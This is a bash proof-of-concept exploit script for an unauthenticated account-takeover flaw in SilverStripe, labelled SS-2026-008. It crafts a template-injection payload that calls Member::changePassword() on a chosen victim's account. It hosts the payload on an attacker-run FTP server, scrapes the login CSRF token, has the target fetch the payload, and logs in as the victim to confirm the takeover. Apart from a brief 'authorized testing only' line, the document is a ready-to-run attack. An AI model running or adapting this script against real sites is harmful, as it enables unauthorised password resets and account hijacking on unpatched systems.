#!/usr/bin/env bash
#
# ss2026008_takeover_poc.sh
#
# SilverStripe SS-2026-008 — Unauthenticated ACCOUNT TAKEOVER.
#
# The same unauthenticated template-injection primitive that reads the database can
# also CALL METHODS on the objects it reaches. A SilverStripe template can loop a
# filtered Member and call Member::changePassword() on it — which writes to the DB.
# So an anonymous attacker can reset ANY user's password and log in as them.
#
# Payload (looped so the method runs in the Member's scope):
#   <% loop $List('SilverStripe\Security\Member').filter('Email','<victim>') %>
#       $changePassword('<newpass>')
#   <% end_loop %>
#
# This is METHOD DISPATCH, not the <%t %> injection, so it works on every
# SS-2026-008-vulnerable build — including ones already patched for CVE-2026-54721
# (template-engine 1.0.1/1.0.2). Fixed by the Nov 2026 release (framework 6.3.10 /
# template-engine 1.0.3).
#
# >>> Authorized security testing / research only. <<<
# Requirements: bash, curl, python3 + pyftpdlib
#
# Usage:
#   ./ss2026008_takeover_poc.sh
#   TARGET=http://victim:8080 VICTIM=admin@lab.local NEWPASS='Pwned_123!' ./ss2026008_takeover_poc.sh
#
set -euo pipefail

TARGET="${TARGET:-http://127.0.0.1:8091}"
FORM_PATH="${FORM_PATH:-/Security/login/default/LoginForm}"
LISTEN_HOST="${LISTEN_HOST:-host.docker.internal}"
BIND_ADDR="${BIND_ADDR:-0.0.0.0}"
FTP_PORT="${FTP_PORT:-2121}"
VICTIM="${VICTIM:-admin@lab.local}"
NEWPASS="${NEWPASS:-Pwned_By_SSTI_$RANDOM!}"

WORKDIR="$(mktemp -d)"; PAYLOAD="${WORKDIR}/pw.ss"; JAR="${WORKDIR}/jar.txt"; LJAR="${WORKDIR}/login.txt"; FTP_PID=""
cleanup(){ [ -n "${FTP_PID}" ] && kill "${FTP_PID}" 2>/dev/null || true; rm -rf "${WORKDIR}"; }
trap cleanup EXIT
say(){ printf '\033[1;34m[*]\033[0m %s\n' "$*"; }
ok(){  printf '\033[1;32m[+]\033[0m %s\n' "$*"; }
err(){ printf '\033[1;31m[!]\033[0m %s\n' "$*" >&2; }

command -v curl >/dev/null || { err "curl required"; exit 1; }
python3 -c 'import pyftpdlib' 2>/dev/null || { err "pip install pyftpdlib"; exit 1; }

# 1) craft the password-reset template (loop so changePassword runs in Member scope)
cat > "${PAYLOAD}" <<EOF
<% loop \$List('SilverStripe\\Security\\Member').filter('Email','${VICTIM}') %>\$changePassword('${NEWPASS}')<% end_loop %>
EOF
say "Victim: ${VICTIM}   New password: ${NEWPASS}"
say "Payload: $(cat "${PAYLOAD}")"

# 2) attacker FTP
python3 -m pyftpdlib -i "${BIND_ADDR}" -p "${FTP_PORT}" -d "${WORKDIR}" >/dev/null 2>&1 &
FTP_PID=$!; sleep 1
kill -0 "${FTP_PID}" 2>/dev/null || { err "FTP failed to start (port in use?)"; exit 1; }

# 3) scrape CSRF token (unauthenticated)
SID="$(curl -s -c "${JAR}" "${TARGET}/Security/login" \
      | grep -oE 'name="SecurityID"[^>]*value="[^"]+"' | grep -oE 'value="[^"]+"' | head -1 | cut -d'"' -f2)"
[ -n "${SID}" ] && ok "SecurityID=${SID}" || { err "no SecurityID"; exit 1; }

# 4) fire the reset
say "Resetting ${VICTIM}'s password via SS-2026-008 ..."
curl -s -b "${JAR}" \
  --data-urlencode "Email=x@x.com" --data-urlencode "Password=x" \
  --data-urlencode "SecurityID=${SID}" \
  --data-urlencode "action_setTemplate=1" \
  --data-urlencode "T=ftp://${LISTEN_HOST}:${FTP_PORT}/pw.ss" \
  "${TARGET}${FORM_PATH}/httpSubmission/forTemplate" >/dev/null
ok "Reset request sent (the rendered 'error' is just the method's return value — the write already happened)."

# 5) prove it: log in as the victim with the password WE set, then confirm the
#    session is authenticated (the login page then shows a "Log out" link).
say "Logging in as ${VICTIM} with the new password ..."
LSID="$(curl -s -c "${LJAR}" "${TARGET}/Security/login" \
       | grep -oE 'name="SecurityID"[^>]*value="[^"]+"' | grep -oE 'value="[^"]+"' | head -1 | cut -d'"' -f2)"
curl -s -o /dev/null -b "${LJAR}" -c "${LJAR}" \
  --data-urlencode "Email=${VICTIM}" --data-urlencode "Password=${NEWPASS}" \
  --data-urlencode "SecurityID=${LSID}" --data-urlencode "action_doLogin=Log in" \
  "${TARGET}${FORM_PATH}" >/dev/null
if curl -s -b "${LJAR}" "${TARGET}/Security/login" | grep -qiE 'log ?out|logged in as'; then
  ok "Authenticated session established — UNAUTHENTICATED ACCOUNT TAKEOVER confirmed as ${VICTIM}."
  ok "Credentials are now: ${VICTIM} / ${NEWPASS}"
else
  err "Could not confirm an authenticated session (target may be patched, or login rate-limited)."
  err "The password reset itself likely worked — try manually: ${VICTIM} / ${NEWPASS}"
fi
